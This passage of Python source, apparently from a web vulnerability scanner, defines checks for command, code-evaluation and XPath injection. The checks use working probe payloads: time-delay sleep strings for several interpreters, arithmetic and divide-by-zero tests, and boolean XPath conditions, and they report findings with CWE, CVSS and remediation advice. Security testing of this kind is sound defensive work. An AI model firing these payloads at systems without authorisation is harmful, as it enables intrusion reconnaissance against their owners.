            send(ctx, point, payload)
            ctx.extra["cmdi_tickets"].append((listener, ticket, point, label, payload))

    def _finding(self, point: Point, title: str, proof: str, technique: str, payload: str, evidence: list, tags: list[str]) -> Finding:
        return point_finding(
            point,
            title=title,
            bug_class=self.bug_class,
            severity="critical",
            confidence="confirmed",
            description=f"{proof}. The value of {point.label} reaches a system shell ({technique}). Payload: {describe(payload)}.",
            impact="An attacker can run any command on the server.",
            remediation="Do not call a shell. Pass arguments as a list (no shell=True) and allowlist the accepted values.",
            cwe="CWE-78",
            cvss_vector=RCE_VECTOR,
            evidence=evidence,
            tags=["rce", "cmdi", *tags],
        )


# --- code evaluation ---------------------------------------------------------------


@register
class CodeInjectionCheck(PointCheck):
    name = "code_injection"
    bug_class = "injection.code"
    risk = "active"
    description = "Input passed to eval/exec-style functions in Python, PHP, Ruby, JavaScript, Perl or expression languages"

    _SLEEPERS = (
        ("Python", lambda d: f"__import__('time').sleep({d})"),
        ("PHP, Ruby or Perl", lambda d: f"sleep({d});"),
        ("Python (inside single quotes)", lambda d: f"'+str(__import__('time').sleep({d}))+'"),
        ("PHP (inside single quotes)", lambda d: f"'.sleep({d}).'"),
        ("Ruby or Perl (inside single quotes)", lambda d: f"'+sleep({d}).to_s+'"),
        ("Python (inside double quotes)", lambda d: f"\"+str(__import__('time').sleep({d}))+\""),
        ("PHP (inside double quotes)", lambda d: f"{{${{sleep({d})}}}}"),
        ("Java or Groovy", lambda d: f"${{T(java.lang.Thread).sleep({d}000)}}"),
    )

    def probe(self, ctx: ScanContext, point: Point) -> Finding | None:
        base = baseline(ctx, point)
        if base.status == 0:
            return None
        name = token("zq")
        resp = send(ctx, point, name)
        language = evaluated_identifier(resp.body, name)
        if language:
            return self._finding(point, language, f"The interpreter tried to look up the made-up name {name}", name, [resp.evidence(f"payload: {name}")], True)
        printed = self._prints_result(ctx, point, base)
        if printed:
            return self._finding(point, "the server", f"{printed[0]} was calculated on the server", printed[0], [printed[1].evidence(f"payload: {printed[0]}")], True)
        calculates = self._divides(ctx, point)
        if ctx.guard.allows("time_based") and not ctx.quick:
            for language, payload in self._SLEEPERS[: len(self._SLEEPERS) if ctx.deep or calculates else 3]:
                verdict = time_oracle(ctx, point, payload)
                if verdict:
                    return self._finding(point, language, f"The program paused for as long as asked: {verdict.detail}", verdict.true_value, verdict.evidence(), True)
        if calculates:
            return self._finding(point, "an expression evaluator", f"Dividing by a hidden zero fails and dividing by a hidden one works ({calculates.detail})", calculates.false_value, calculates.evidence(), False)
        return None

    @staticmethod
    def _prints_result(ctx: ScanContext, point: Point, base: Response) -> tuple[str, Response] | None:
        for _ in range(2):
            a, b = _mid(1000, 9999), _mid(1000, 9999)
            resp = send(ctx, point, f"{a}*{b}")
            if not _number_shown(resp.body, a * b) or _number_shown(base.body, a * b):
                return None
        return f"{a}*{b}", resp

    @staticmethod
    def _divides(ctx: ScanContext, point: Point) -> Verdict | None:
        """x/(a-b) works and x/(a-a) does not: only something that calculates can tell them apart."""
        works = lambda n, m: f"{n}/({m}-{n})"  # noqa: E731
        fails = lambda n, m: f"{n}/({m}-{m})"  # noqa: E731
        first: tuple[str, str] | None = None
        verdict = Verdict()
        for i in range(3):
            n = _mid(1000, 5000)
            m = n + _mid(1, 900)
            good, bad = send(ctx, point, works(n, m)), send(ctx, point, fails(n, m))
            if 0 in (good.status, bad.status):
                return None
            views = (_view(good, works(n, m)), _view(bad, fails(n, m)))
            if views[0] == views[1] or (first and views != first):
                return None
            first = views
            verdict.responses = [(f"payload: {works(n, m)}", good), (f"payload: {fails(n, m)}", bad)]
            verdict.true_value, verdict.false_value = works(n, m), fails(n, m)
        verdict.detail = "3 rounds with different random numbers all agreed"
        return verdict

    def _finding(self, point: Point, language: str, proof: str, payload: str, evidence: list, sure: bool) -> Finding:
        return point_finding(
            point,
            title="Code injection",
            bug_class=self.bug_class,
            severity="critical" if sure else "high",
            confidence="confirmed" if sure else "likely",
            description=f"{proof}, so the value of {point.label} is executed as code by {language}. Payload: {describe(payload)}.",
            impact="An attacker can run their own code inside the application.",
            remediation="Remove eval/exec on user input. Parse the value with a strict parser or map it to a fixed list of actions.",
            cwe="CWE-95",
            cvss_vector=RCE_VECTOR if sure else "CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H",
            evidence=evidence,
            tags=["rce", "code-injection"],
        )


# --- XPath ---------------------------------------------------------------------------


@register
class XpathInjectionCheck(PointCheck):
    name = "xpath"
    bug_class = "injection.xpath"
    risk = "active"
    description = "XPath injection: parser errors and true/false conditions that only XPath understands"

    def probe(self, ctx: ScanContext, point: Point) -> Finding | None:
        base = baseline(ctx, point)
        if base.status == 0:
            return None
        for suffix in ("'", '"', "']", "[" if ctx.deep else "'"):
            resp = send(ctx, point, point.value + suffix)
            product, message = new_error("xpath", resp.body, base.body)
            if product:
                return self._finding(point, f"{product} answered: {message[:300]}", "error-based", point.value + suffix, [base.evidence("original value"), resp.evidence(f"payload: {point.value + suffix}")])
        # string-length() exists in XPath and in no SQL dialect or shell. XPath can only read, so 'or' is harmless here.
        for q in ("'", '"', ""):
            text, one = q or "'", f"{q}1{q}"
            # string-length of a four-digit number is 4, so n + 4 = m only holds when XPath really runs.
            test = lambda n, m, t=text: f"string-length({t}{n}{t})+{n}={m}"  # noqa: E731
            for joiner in ("or", "and"):
                if joiner == "or":
                    quiet = lambda n, m: f"{point.value}{q} or {test(n, n + 5)} or {one}={q}2"  # noqa: E731
                    loud = lambda n, m: f"{point.value}{q} or {test(n, n + 4)} or {one}={q}2"  # noqa: E731
                else:
                    quiet = lambda n, m: f"{point.value}{q} and {test(n, n + 4)} and {one}={q}1"  # noqa: E731
                    loud = lambda n, m: f"{point.value}{q} and {test(n, n + 5)} and {one}={q}1"  # noqa: E731
                verdict = boolean_oracle(ctx, point, quiet, loud)
                if verdict:
                    return self._finding(point, f"A true or false XPath condition decides which page comes back ({verdict.detail})", "boolean-based", verdict.false_value, verdict.evidence())
        return None

    def _finding(self, point: Point, proof: str, kind: str, payload: str, evidence: list) -> Finding:
        return point_finding(
            point,
            title=f"XPath injection ({kind})",
            bug_class=self.bug_class,
            severity="high",
            confidence="confirmed",
            description=f"{proof}. The value of {point.label} is concatenated into an XPath query. Payload: {describe(payload)}.",
            impact="An attacker can bypass login and read the whole XML document behind the query.",
            remediation="Use parameterised XPath (variables) and allow only the characters the field needs.",
            cwe="CWE-643",
            cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:N",
            evidence=evidence,
            tags=["xpath", kind],
        )
